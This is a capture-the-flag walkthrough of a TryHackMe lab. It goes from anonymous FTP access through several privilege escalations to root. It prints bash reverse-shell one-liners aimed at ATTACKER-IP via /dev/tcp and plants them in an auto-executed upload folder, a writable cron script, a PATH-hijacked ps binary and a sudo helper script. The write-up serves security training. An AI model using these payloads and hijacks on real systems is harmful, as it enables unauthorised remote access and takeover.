
Room link : https://tryhackme.com/room/jump

 I started by scanning the target with nmap
 ![[jump1.png]]

Findings:

Two ports open :
-port 21 FTP (Allows anonymous login )
-port 22 SSH

I login in the FTP service  and listed two directories :
    1.)pub
    2.)incoming


I went to the pub directory and found a file called README.txt .I use get to download it.
   ![[jump3.png]]
Inside the file I found this text :
![[jump4.png]]

The message revealed that files placed in the incoming director are executed on arrival.This indicate a reverse shell  can be uploaded to this directory and get executed automatically.

I order to catch the reverse shell connection I started a listener using Netcat with this command :

*nc -lvnp 4444*

Then went ahead to create a file containing the the reverse shell payload :

*#!bin/bash*
*bash -i  >& /dev/tcp/ATTACKER-IP/4444 0>&1*

Then uploaded the shell in the /incoming directory using :

*put /file/path filename.sh*

After some seconds I received the reverse shell  connection:

![[jump7.png]]

I got the flag in the recon_user home directory 
	
**ESCALATING TO dev_user**

To monitor sheduled tasks or scripts run by other user I used a tool called **pspy64** .

Download link : https://github.com/DominicBreuker/pspy

pspy is a command line tool designed to snoop on processes without need for root permissions. It allows you to see commands run by other users, cron jobs, etc. as they execute

I started a python server in the directory containing the pspy64 file  with 
*python3  -m http.server* 

Then used  *wget http://<ATTACKER-IP>/pspy64*  on the previos recon_user shell 
after verifying the file had been uploaded successfully  I made it executable using :

*chmod +x pspy64* 

Then proceeded to execute it

*./pspy64*

In the output I noticed file named backup.sh owned by the  UID 1002  which corresponds to the dev_user

![[jump11.png]]


Checking the permissions of the file I discovered its world writable 

![[jump13.png]]

So I added a payload for establishing a reverse shell with will execute as dev_user


*echo '#!/bin/bash\nbash  -i >& /dev/tcp/ATTACKER-IP/ATTACKER-PORT 0>&1' > /opt/dev/backup.sh*

![[jump14.png]]

After a few seconds I recieved a reverse shell connected as the dev user 
![[jump15.png]]

found the flag in the dev_user home directory

**Escalating to to monitor_user** 

From the pspy output I observed a file named healthcheck owned by the UID 1003 which corresponds to monitor_user

Inspecting  the contents of heathcheck  I discovered that :

![[jump17.png]]   

The ps command is run without specifying its full path .This mean that I can place my own executable path


![[jump18.png]]

I inspected the service configuration using  systemctl cat healthcheck` to establish its execution context and environment.

![[Pasted image 20261111144236.png]]


The configuration revealed two important details:

- The service ran as monitor_user.
    
- Its PATH environment variable placed  /opt/dev/bin  before  /usr/local/bin  and  /usr/bin.

Consequently, if an executable named `ps` existed in `/opt/dev/bin`, it would be selected before the legitimate system binary.

Next, I examined the permissions of /opt/dev/bin  and its contents.
![[Pasted image 20261111144617.png]]

The directory was owned by  dev_user , who had write permissions. This meant I could create or modify files within it.

![[Pasted image 20261111144658.png]]

I also discovered an existing ps  file in the directory, which I could modify.

I replaced the contents of `/opt/dev/bin/ps` with a Bash reverse-shell payload configured to connect to my attacking machine at `192.168.xxx.xxx:4446`.

*echo '#!/bin/bash*  
*bash -i >& /dev/tcp/192.168.xxx.xxx/4446 0>&1' > /opt/dev/bin/ps*

I then granted the file executable permissions using `chmod +x`.

*chmod +x /opt/dev/bin/ps*

After waiting a few seconds I got a reverse shell connection..and found the third flag in the monitor_user home directory

**Escalating to ops_user**

After obtaining a shell as monitor_user, I checked the available sudo permissions using **sudo -l.**

The output revealed that monitor_user  could execute /usr/local/bin/deploy.sh  as ops_user without requiring a password.
![[Pasted image 20261111171602.png]]

I examined the permissions and contents of deploy.sh.
The script was owned by `ops_user` and contained the following commands:
![[Pasted image 20261111171738.png]]


The script changed into  /opt/app  and executed deploy_helper.sh using a relative path.

I navigated to `/opt/app` and inspected the helper script.

![[Pasted image 20261111172003.png]]

Its permissions revealed that  deploy_helper.sh  was owned by monitor_user, and I had write access to it.
This was the critical finding: although deploy.sh ran as ops_user , it executed a helper script that I could modify as monitor_user.

I replaced the contents of  deploy_helper.sh with a Bash reverse-shell payload

![[Pasted image 20261111172857.png]]

The reverse shell connection was established once the deployment script executed.
I found the forth flag in the ops_user home directory.

**Escalating to root**

After obtaining access as ops_user, I inspected the available sudo permissions using *sudo -l*

![[Pasted image 20261111173903.png]]
The output revealed that `ops_user` could execute `/usr/bin/less` as `root` without requiring a password.
Since less is a file-paging utility, it can display file contents. In this case, the sudo permission allowed me to read files that would otherwise be inaccessible to  ops_user.

I used the following command to access the root flag:


*sudo less /root/flag.txt*
























